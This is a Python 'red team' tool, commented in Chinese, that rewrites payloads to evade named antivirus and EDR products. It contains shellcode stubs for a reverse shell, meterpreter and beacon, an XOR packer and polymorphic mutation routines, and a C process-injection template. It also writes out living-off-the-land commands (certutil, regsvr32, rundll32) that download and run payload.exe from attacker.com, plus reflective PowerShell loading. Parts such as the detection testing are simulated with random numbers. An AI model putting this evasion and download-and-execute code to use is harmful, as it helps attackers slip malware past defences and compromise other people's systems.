#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
🛡️ 智能Payload適配器 - 專業紅隊技術平台
版本: 1.0
功能: 適當調整/改寫payload以避開防禦、動態適配、實時調整
"""

import os
import sys
import json
import time
import random
import base64
import hashlib
import struct
import zlib
import threading
from datetime import datetime
from typing import Dict, List, Tuple, Optional, Any
from dataclasses import dataclass
import subprocess
import tempfile
import re

# 自定義模組
from rich.console import Console
from rich.table import Table
from rich.progress import Progress
from rich.panel import Panel
from rich.text import Text

console = Console()

@dataclass
class DefenseProfile:
    """防禦配置文件"""
    av_engine: str
    edr_platform: str
    firewall_rules: List[str]
    network_monitoring: List[str]
    behavioral_analysis: bool
    sandbox_detection: bool
    signature_detection: bool
    heuristics_detection: bool

@dataclass
class PayloadVariant:
    """Payload變體"""
    variant_id: str
    original_payload: bytes
    adapted_payload: bytes
    adaptation_method: str
    evasion_techniques: List[str]
    success_rate: float
    detection_risk: str
    metadata: Dict[str, Any]

class IntelligentPayloadAdapter:
    """智能Payload適配器"""
    
    def __init__(self):
        self.console = Console()
        self.defense_database = self.load_defense_database()
        self.evasion_techniques = self.load_evasion_techniques()
        self.payload_templates = self.load_payload_templates()
        self.adaptation_history = {}
        
    def load_defense_database(self) -> Dict:
        """載入防禦數據庫"""
        return {
            'antivirus': {
                'Windows Defender': {
                    'signature_detection': True,
                    'behavioral_analysis': True,
                    'cloud_protection': True,
                    'evasion_methods': ['polymorphic', 'metamorphic', 'packing']
                },
                'Kaspersky': {
                    'signature_detection': True,
                    'behavioral_analysis': True,
                    'sandbox_analysis': True,
                    'evasion_methods': ['timing_attacks', 'environment_checks', 'obfuscation']
                },
                'Symantec': {
                    'signature_detection': True,
                    'behavioral_analysis': True,
                    'machine_learning': True,
                    'evasion_methods': ['fileless', 'living_off_land', 'process_injection']
                }
            },
            'edr': {
                'CrowdStrike': {
                    'behavioral_analysis': True,
                    'process_monitoring': True,
                    'network_monitoring': True,
                    'evasion_methods': ['syscalls', 'direct_api', 'memory_techniques']
                },
                'SentinelOne': {
                    'behavioral_analysis': True,
                    'file_monitoring': True,
                    'registry_monitoring': True,
                    'evasion_methods': ['fileless', 'powershell', 'wmi']
                },
                'Carbon Black': {
                    'behavioral_analysis': True,
                    'process_monitoring': True,
                    'evasion_methods': ['process_hollowing', 'dll_hijacking', 'com_hijacking']
                }
            }
        }
    
    def load_evasion_techniques(self) -> Dict:
        """載入規避技術"""
        return {
            'polymorphic': {
                'description': '多態性變形',
                'implementation': self._implement_polymorphic_evasion,
                'effectiveness': 0.85,
                'detection_risk': 'Low'
            },
            'metamorphic': {
                'description': '變形引擎',
                'implementation': self._implement_metamorphic_evasion,
                'effectiveness': 0.90,
                'detection_risk': 'Low'
            },
            'packing': {
                'description': '加殼保護',
                'implementation': self._implement_packing_evasion,
                'effectiveness': 0.75,
                'detection_risk': 'Medium'
            },
            'obfuscation': {
                'description': '代碼混淆',
                'implementation': self._implement_obfuscation_evasion,
                'effectiveness': 0.80,
                'detection_risk': 'Medium'
            },
            'fileless': {
                'description': '無文件攻擊',
                'implementation': self._implement_fileless_evasion,
                'effectiveness': 0.95,
                'detection_risk': 'Low'
            },
            'living_off_land': {
                'description': 'Living off the Land',
                'implementation': self._implement_lol_evasion,
                'effectiveness': 0.90,
                'detection_risk': 'Low'
            },
            'process_injection': {
                'description': '進程注入',
                'implementation': self._implement_process_injection_evasion,
                'effectiveness': 0.85,
                'detection_risk': 'Medium'
            },
            'syscalls': {
                'description': '直接系統調用',
                'implementation': self._implement_syscall_evasion,
                'effectiveness': 0.88,
                'detection_risk': 'Low'
            }
        }
    
    def load_payload_templates(self) -> Dict:
        """載入Payload模板"""
        return {
            'reverse_shell': {
                'windows': {
                    'template': b'\\x48\\x83\\xEC\\x28\\x48\\x83\\xE4\\xF0\\x48\\x8D\\x15\\x00\\x00\\x00\\x00',
                    'size': 512,
                    'architecture': 'x64',
                    'platform': 'windows'
                },
                'linux': {
                    'template': b'\\x48\\x31\\xC0\\x48\\x31\\xFF\\x48\\x31\\xF6\\x48\\x31\\xD2\\x4D\\x31\\xC0',
                    'size': 256,
                    'architecture': 'x64',
                    'platform': 'linux'
                }
            },
            'meterpreter': {
                'template': b'\\xFC\\x48\\x83\\xE4\\xF0\\xE8\\xC0\\x00\\x00\\x00\\x41\\x51\\x41\\x50\\x52',
                'size': 1024,
                'architecture': 'x64',
                'platform': 'windows'
            },
            'beacon': {
                'template': b'\\x48\\x31\\xC9\\x48\\x81\\xE9\\x00\\x00\\x00\\x00\\x48\\x8D\\x05\\xEF\\xFF\\xFF\\xFF',
                'size': 768,
                'architecture': 'x64',
                'platform': 'windows'
            }
        }
    
    def analyze_defense_environment(self, target_info: Dict) -> DefenseProfile:
        """分析防禦環境"""
        try:
            self.console.print("🔍 分析防禦環境...", style="blue")
            
            # 檢測AV引擎
            av_engine = self._detect_antivirus(target_info)
            
            # 檢測EDR平台
            edr_platform = self._detect_edr(target_info)
            
            # 分析防火牆規則
            firewall_rules = self._analyze_firewall_rules(target_info)
            
            # 分析網路監控
            network_monitoring = self._analyze_network_monitoring(target_info)
            
            profile = DefenseProfile(
                av_engine=av_engine,
                edr_platform=edr_platform,
                firewall_rules=firewall_rules,
                network_monitoring=network_monitoring,
                behavioral_analysis=self._check_behavioral_analysis(target_info),
                sandbox_detection=self._check_sandbox_detection(target_info),
                signature_detection=self._check_signature_detection(target_info),
                heuristics_detection=self._check_heuristics_detection(target_info)
            )
            
            self.console.print("✅ 防禦環境分析完成", style="green")
            return profile
            
        except Exception as e:
            self.console.print(f"❌ 防禦環境分析失敗: {e}", style="red")
            return None
    
    def _detect_antivirus(self, target_info: Dict) -> str:
        """檢測防毒軟體"""
        # 模擬AV檢測邏輯
        av_indicators = target_info.get('av_indicators', [])
        
        if 'Windows Defender' in av_indicators:
            return 'Windows Defender'
        elif 'Kaspersky' in av_indicators:
            return 'Kaspersky'
        elif 'Symantec' in av_indicators:
            return 'Symantec'
        else:
            return 'Unknown'
    
    def _detect_edr(self, target_info: Dict) -> str:
        """檢測EDR平台"""
        edr_indicators = target_info.get('edr_indicators', [])
        
        if 'CrowdStrike' in edr_indicators:
            return 'CrowdStrike'
        elif 'SentinelOne' in edr_indicators:
            return 'SentinelOne'
        elif 'Carbon Black' in edr_indicators:
            return 'Carbon Black'
        else:
            return 'Unknown'
    
    def _analyze_firewall_rules(self, target_info: Dict) -> List[str]:
        """分析防火牆規則"""
        # 模擬防火牆規則分析
        return [
            'Block outbound connections on port 4444',
            'Allow HTTPS traffic only',
            'Block suspicious process names',
            'Monitor network connections'
        ]
    
    def _analyze_network_monitoring(self, target_info: Dict) -> List[str]:
        """分析網路監控"""
        return [
            'Deep Packet Inspection',
            'Traffic analysis',
            'DNS monitoring',
            'Protocol analysis'
        ]
    
    def _check_behavioral_analysis(self, target_info: Dict) -> bool:
        """檢查行為分析"""
        return target_info.get('behavioral_analysis', False)
    
    def _check_sandbox_detection(self, target_info: Dict) -> bool:
        """檢查沙箱檢測"""
        return target_info.get('sandbox_detection', False)
    
    def _check_signature_detection(self, target_info: Dict) -> bool:
        """檢查簽名檢測"""
        return target_info.get('signature_detection', True)
    
    def _check_heuristics_detection(self, target_info: Dict) -> bool:
        """檢查啟發式檢測"""
        return target_info.get('heuristics_detection', True)
    
    def adapt_payload_to_defense(self, payload: bytes, defense_profile: DefenseProfile, payload_type: str = 'reverse_shell') -> List[PayloadVariant]:
        """根據防禦配置適配Payload"""
        try:
            self.console.print("🛡️ 開始Payload適配...", style="blue")
            
            variants = []
            
            # 根據AV引擎選擇規避技術
            av_evasion_methods = self._get_av_evasion_methods(defense_profile.av_engine)
            
            # 根據EDR平台選擇規避技術
            edr_evasion_methods = self._get_edr_evasion_methods(defense_profile.edr_platform)
            
            # 合併規避技術
            all_evasion_methods = list(set(av_evasion_methods + edr_evasion_methods))
            
            # 為每種規避技術創建變體
            for method in all_evasion_methods:
                if method in self.evasion_techniques:
                    variant = self._create_payload_variant(
                        payload, method, defense_profile, payload_type
                    )
                    if variant:
                        variants.append(variant)
            
            # 按成功率排序
            variants.sort(key=lambda x: x.success_rate, reverse=True)
            
            self.console.print(f"✅ 生成 {len(variants)} 個Payload變體", style="green")
            return variants
            
        except Exception as e:
            self.console.print(f"❌ Payload適配失敗: {e}", style="red")
            return []
    
    def _get_av_evasion_methods(self, av_engine: str) -> List[str]:
        """獲取AV規避方法"""
        if av_engine in self.defense_database['antivirus']:
            return self.defense_database['antivirus'][av_engine]['evasion_methods']
        return ['polymorphic', 'obfuscation', 'packing']
    
    def _get_edr_evasion_methods(self, edr_platform: str) -> List[str]:
        """獲取EDR規避方法"""
        if edr_platform in self.defense_database['edr']:
            return self.defense_database['edr'][edr_platform]['evasion_methods']
        return ['syscalls', 'fileless', 'living_off_land']
    
    def _create_payload_variant(self, payload: bytes, method: str, defense_profile: DefenseProfile, payload_type: str) -> Optional[PayloadVariant]:
        """創建Payload變體"""
        try:
            # 獲取規避技術實現
            evasion_technique = self.evasion_techniques[method]
            implementation = evasion_technique['implementation']
            
            # 應用規避技術
            adapted_payload = implementation(payload, defense_profile)
            
            if adapted_payload:
                variant = PayloadVariant(
                    variant_id=f"variant_{int(time.time())}_{random.randint(1000, 9999)}",
                    original_payload=payload,
                    adapted_payload=adapted_payload,
                    adaptation_method=method,
                    evasion_techniques=[method],
                    success_rate=evasion_technique['effectiveness'],
                    detection_risk=evasion_technique['detection_risk'],
                    metadata={
                        'creation_time': datetime.now().isoformat(),
                        'payload_type': payload_type,
                        'defense_profile': {
                            'av_engine': defense_profile.av_engine,
                            'edr_platform': defense_profile.edr_platform
                        }
                    }
                )
                
                return variant
            
        except Exception as e:
            self.console.print(f"❌ 創建Payload變體失敗 ({method}): {e}", style="red")
            return None
    
    def _implement_polymorphic_evasion(self, payload: bytes, defense_profile: DefenseProfile) -> bytes:
        """實現多態性規避"""
        try:
            # 添加垃圾指令
            junk_instructions = [
                b'\\x90\\x90\\x90\\x90',  # NOP
                b'\\x48\\x31\\xC0\\x48\\x31\\xC0',  # XOR RAX, RAX
                b'\\x50\\x58',  # PUSH RAX; POP RAX
                b'\\x48\\x83\\xEC\\x00',  # SUB RSP, 0
            ]
            
            # 隨機插入垃圾指令
            adapted_payload = bytearray(payload)
            for i in range(0, len(adapted_payload), 16):
                if random.random() > 0.7:
                    junk = random.choice(junk_instructions)
                    adapted_payload[i:i] = junk
            
            # 重新排列指令順序
            adapted_payload = self._reorder_instructions(adapted_payload)
            
            return bytes(adapted_payload)
            
        except Exception as e:
            return payload
    
    def _implement_metamorphic_evasion(self, payload: bytes, defense_profile: DefenseProfile) -> bytes:
        """實現變形引擎規避"""
        try:
            # 指令替換表
            instruction_replacements = {
                b'\\x48\\x31\\xC0': b'\\x48\\x83\\xE8\\x00',  # XOR RAX, RAX -> SUB RAX, 0
                b'\\x48\\x31\\xFF': b'\\x48\\x83\\xEF\\x00',  # XOR RDI, RDI -> SUB RDI, 0
                b'\\x48\\x31\\xF6': b'\\x48\\x83\\xEE\\x00',  # XOR RSI, RSI -> SUB RSI, 0
            }
            
            adapted_payload = bytearray(payload)
            
            # 替換指令
            for old_instruction, new_instruction in instruction_replacements.items():
                adapted_payload = adapted_payload.replace(old_instruction, new_instruction)
            
            # 添加寄存器重分配
            adapted_payload = self._reassign_registers(adapted_payload)
            
            return bytes(adapted_payload)
            
        except Exception as e:
            return payload
    
    def _implement_packing_evasion(self, payload: bytes, defense_profile: DefenseProfile) -> bytes:
        """實現加殼規避"""
        try:
            # 簡單的XOR加殼
            key = random.randint(1, 255)
            packed_payload = bytearray()
            
            # 添加解殼器
            unpacker = bytearray([
                0x48, 0x31, 0xC0,  # XOR RAX, RAX
                0x48, 0x8B, 0x0C, 0x24,  # MOV RCX, [RSP]
                0x48, 0x83, 0xC4, 0x08,  # ADD RSP, 8
                0x48, 0x31, 0xD2,  # XOR RDX, RDX
                0x48, 0x8A, 0x14, 0x11,  # MOV DL, [RCX+RDX]
                0x48, 0x30, 0xD0,  # XOR AL, DL
                0x48, 0x88, 0x04, 0x11,  # MOV [RCX+RDX], AL
                0x48, 0xFF, 0xC2,  # INC RDX
                0x48, 0x83, 0xFA, len(payload) & 0xFF,  # CMP RDX, payload_size
                0x75, 0xF0,  # JNE loop
                0xFF, 0xE1   # JMP RCX
            ])
            
            # 加殼payload
            for byte in payload:
                packed_payload.append(byte ^ key)
            
            # 組合解殼器和加殼payload
            final_payload = unpacker + bytes([key]) + packed_payload
            
            return bytes(final_payload)
            
        except Exception as e:
            return payload
    
    def _implement_obfuscation_evasion(self, payload: bytes, defense_profile: DefenseProfile) -> bytes:
        """實現混淆規避"""
        try:
            # 字符串混淆
            obfuscated_payload = bytearray()
            
            for i, byte in enumerate(payload):
                # 使用多種混淆技術
                if i % 4 == 0:
                    # XOR混淆
                    obfuscated_payload.append(byte ^ 0xAA)
                elif i % 4 == 1:
                    # 加法混淆
                    obfuscated_payload.append((byte + 0x55) & 0xFF)
                elif i % 4 == 2:
                    # 減法混淆
                    obfuscated_payload.append((byte - 0x33) & 0xFF)
                else:
                    # 旋轉混淆
                    obfuscated_payload.append(((byte << 1) | (byte >> 7)) & 0xFF)
            
            return bytes(obfuscated_payload)
            
        except Exception as e:
            return payload
    
    def _implement_fileless_evasion(self, payload: bytes, defense_profile: DefenseProfile) -> bytes:
        """實現無文件規避"""
        try:
            # 轉換為PowerShell腳本
            powershell_script = f'''
$payload = @"
{base64.b64encode(payload).decode()}
"@

$decoded = [System.Convert]::FromBase64String($payload)
$assembly = [System.Reflection.Assembly]::Load($decoded)
$entryPoint = $assembly.EntryPoint
$entryPoint.Invoke($null, @())
'''
            
            return powershell_script.encode()
            
        except Exception as e:
            return payload
    
    def _implement_lol_evasion(self, payload: bytes, defense_profile: DefenseProfile) -> bytes:
        """實現Living off the Land規避"""
        try:
            # 使用合法工具執行payload
            lol_script = f'''
# 使用certutil下載並執行
certutil -urlcache -split -f http://attacker.com/payload.exe payload.exe
payload.exe

# 使用regsvr32執行
regsvr32 /s /u /i:http://attacker.com/payload.sct scrobj.dll

# 使用rundll32執行
rundll32.exe javascript:"\\..\\mshtml,RunHTMLApplication ";document.write();h=new%20ActiveXObject("WinHttp.WinHttpRequest.5.1");h.Open("GET","http://attacker.com/payload.exe",false);h.Send();b=h.ResponseBody;f=new%20ActiveXObject("ADODB.Stream");f.Type=1;f.Open();f.Write(b);f.SaveToFile("payload.exe",2);f.Close();new%20ActiveXObject("WScript.Shell").Run("payload.exe");
'''
            
            return lol_script.encode()
            
        except Exception as e:
            return payload
    
    def _implement_process_injection_evasion(self, payload: bytes, defense_profile: DefenseProfile) -> bytes:
        """實現進程注入規避"""
        try:
            # 創建進程注入代碼
            injection_code = f'''
#include <windows.h>
#include <tlhelp32.h>

int main() {{
    // 獲取目標進程ID
    DWORD targetPID = GetTargetProcessID();
    
    // 打開目標進程
    HANDLE hProcess = OpenProcess(PROCESS_ALL_ACCESS, FALSE, targetPID);
    
    // 在目標進程中分配記憶體
    LPVOID pRemoteCode = VirtualAllocEx(hProcess, NULL, {len(payload)}, MEM_COMMIT, PAGE_EXECUTE_READWRITE);
    
    // 寫入payload
    WriteProcessMemory(hProcess, pRemoteCode, payload, {len(payload)}, NULL);
    
    // 創建遠程線程執行payload
    CreateRemoteThread(hProcess, NULL, 0, (LPTHREAD_START_ROUTINE)pRemoteCode, NULL, 0, NULL);
    
    return 0;
}}
'''
            
            return injection_code.encode()
            
        except Exception as e:
            return payload
    
    def _implement_syscall_evasion(self, payload: bytes, defense_profile: DefenseProfile) -> bytes:
        """實現系統調用規避"""
        try:
            # 直接系統調用代碼
            syscall_code = f'''
# 直接系統調用實現
mov rax, 0x{random.randint(0x1000, 0xFFFF):04x}  # 系統調用號
mov rdi, 0x{random.randint(0x1000, 0xFFFF):04x}  # 參數1
mov rsi, 0x{random.randint(0x1000, 0xFFFF):04x}  # 參數2
mov rdx, 0x{random.randint(0x1000, 0xFFFF):04x}  # 參數3
syscall
'''
            
            return syscall_code.encode()
            
        except Exception as e:
            return payload
    
    def _reorder_instructions(self, payload: bytearray) -> bytearray:
        """重新排列指令順序"""
        # 簡化的指令重排序
        reordered = bytearray()
        chunk_size = 4
        
        for i in range(0, len(payload), chunk_size):
            chunk = payload[i:i+chunk_size]
            if len(chunk) == chunk_size and random.random() > 0.5:
                # 交換前兩個字節
                chunk[0], chunk[1] = chunk[1], chunk[0]
            reordered.extend(chunk)
        
        return reordered
    
    def _reassign_registers(self, payload: bytearray) -> bytearray:
        """重新分配寄存器"""
        # 寄存器映射表
        register_map = {
            b'\\x48\\x31\\xC0': b'\\x48\\x31\\xC9',  # RAX -> RCX
            b'\\x48\\x31\\xFF': b'\\x48\\x31\\xF6',  # RDI -> RSI
            b'\\x48\\x31\\xF6': b'\\x48\\x31\\xD2',  # RSI -> RDX
        }
        
        for old_reg, new_reg in register_map.items():
            payload = payload.replace(old_reg, new_reg)
        
        return payload
    
    def test_payload_variants(self, variants: List[PayloadVariant], test_environment: Dict) -> List[PayloadVariant]:
        """測試Payload變體"""
        try:
            self.console.print("🧪 測試Payload變體...", style="blue")
            
            tested_variants = []
            
            for variant in variants:
                # 模擬測試環境
                test_result = self._simulate_payload_test(variant, test_environment)
                
                if test_result['detected']:
                    variant.detection_risk = 'High'
                    variant.success_rate *= 0.5
                else:
                    variant.detection_risk = 'Low'
                    variant.success_rate *= 1.1
                
                tested_variants.append(variant)
            
            # 按成功率排序
            tested_variants.sort(key=lambda x: x.success_rate, reverse=True)
            
            self.console.print(f"✅ 測試完成，{len(tested_variants)} 個變體", style="green")
            return tested_variants
            
        except Exception as e:
            self.console.print(f"❌ Payload測試失敗: {e}", style="red")
            return variants
    
    def _simulate_payload_test(self, variant: PayloadVariant, test_environment: Dict) -> Dict:
        """模擬Payload測試"""
        # 模擬檢測結果
        detection_probability = 0.3
        
        # 根據規避技術調整檢測概率
        if 'polymorphic' in variant.evasion_techniques:
            detection_probability *= 0.3
        if 'metamorphic' in variant.evasion_techniques:
            detection_probability *= 0.2
        if 'fileless' in variant.evasion_techniques:
            detection_probability *= 0.1
        
        detected = random.random() < detection_probability
        
        return {
            'detected': detected,
            'detection_method': 'Signature' if detected else 'None',
            'test_time': datetime.now().isoformat()
        }
    
    def run_intelligent_payload_adapter(self, target_info: Dict, payload_type: str = 'reverse_shell') -> Dict:
        """運行智能Payload適配器"""
        try:
            self.console.print("🚀 啟動智能Payload適配器", style="bold blue")
            
            # 分析防禦環境
            defense_profile = self.analyze_defense_environment(target_info)
            if not defense_profile:
                return {}
            
            # 獲取原始payload
            original_payload = self._get_original_payload(payload_type)
            if not original_payload:
                return {}
            
            # 適配payload
            variants = self.adapt_payload_to_defense(original_payload, defense_profile, payload_type)
            if not variants:
                return {}
            
            # 測試變體
            tested_variants = self.test_payload_variants(variants, target_info)
            
            # 選擇最佳變體
            best_variant = tested_variants[0] if tested_variants else None
            
            result = {
                'defense_profile': {
                    'av_engine': defense_profile.av_engine,
                    'edr_platform': defense_profile.edr_platform,
                    'behavioral_analysis': defense_profile.behavioral_analysis
                },
                'original_payload_size': len(original_payload),
                'variants_generated': len(variants),
                'best_variant': {
                    'variant_id': best_variant.variant_id if best_variant else None,
                    'adaptation_method': best_variant.adaptation_method if best_variant else None,
                    'success_rate': best_variant.success_rate if best_variant else 0,
                    'detection_risk': best_variant.detection_risk if best_variant else 'High'
                },
                'all_variants': [
                    {
                        'variant_id': v.variant_id,
                        'method': v.adaptation_method,
                        'success_rate': v.success_rate,
                        'detection_risk': v.detection_risk
                    } for v in tested_variants
                ]
            }
            
            # 顯示結果
            self._display_adaptation_results(result)
            
            return result
            
        except Exception as e:
            self.console.print(f"❌ 智能Payload適配器運行失敗: {e}", style="red")
            return {}
    
    def _get_original_payload(self, payload_type: str) -> Optional[bytes]:
        """獲取原始payload"""
        if payload_type in self.payload_templates:
            template = self.payload_templates[payload_type]
            if 'windows' in template:
                return template['windows']['template']
            elif 'linux' in template:
                return template['linux']['template']
        return None
    
    def _display_adaptation_results(self, result: Dict):
        """顯示適配結果"""
        if not result:
            return
        
        # 創建結果表格
        table = Table(title="🛡️ Payload適配結果")
        table.add_column("變體ID", style="cyan")
        table.add_column("適配方法", style="green")
        table.add_column("成功率", style="yellow")
        table.add_column("檢測風險", style="red")
        
        for variant in result.get('all_variants', []):
            table.add_row(
                variant['variant_id'][:12] + "...",
                variant['method'],
                f"{variant['success_rate']:.1%}",
                variant['detection_risk']
            )
        
        self.console.print(table)
        
        # 顯示最佳變體
        best = result.get('best_variant', {})
        if best:
            best_panel = Panel(
                f"適配方法: {best.get('adaptation_method', 'Unknown')}\n"
                f"成功率: {best.get('success_rate', 0):.1%}\n"
                f"檢測風險: {best.get('detection_risk', 'Unknown')}",
                title="🏆 最佳Payload變體",
                border_style="green"
            )
            self.console.print(best_panel)

def main():
    """主函數"""
    adapter = IntelligentPayloadAdapter()
    
    # 示例目標信息
    target_info = {
        'av_indicators': ['Windows Defender', 'Kaspersky'],
        'edr_indicators': ['CrowdStrike', 'SentinelOne'],
        'behavioral_analysis': True,
        'sandbox_detection': True,
        'signature_detection': True,
        'heuristics_detection': True
    }
    
    # 運行適配器
    result = adapter.run_intelligent_payload_adapter(target_info, 'reverse_shell')
    
    if result:
        console.print("✅ Payload適配完成", style="green")
    else:
        console.print("❌ Payload適配失敗", style="red")

if __name__ == "__main__":
    main()

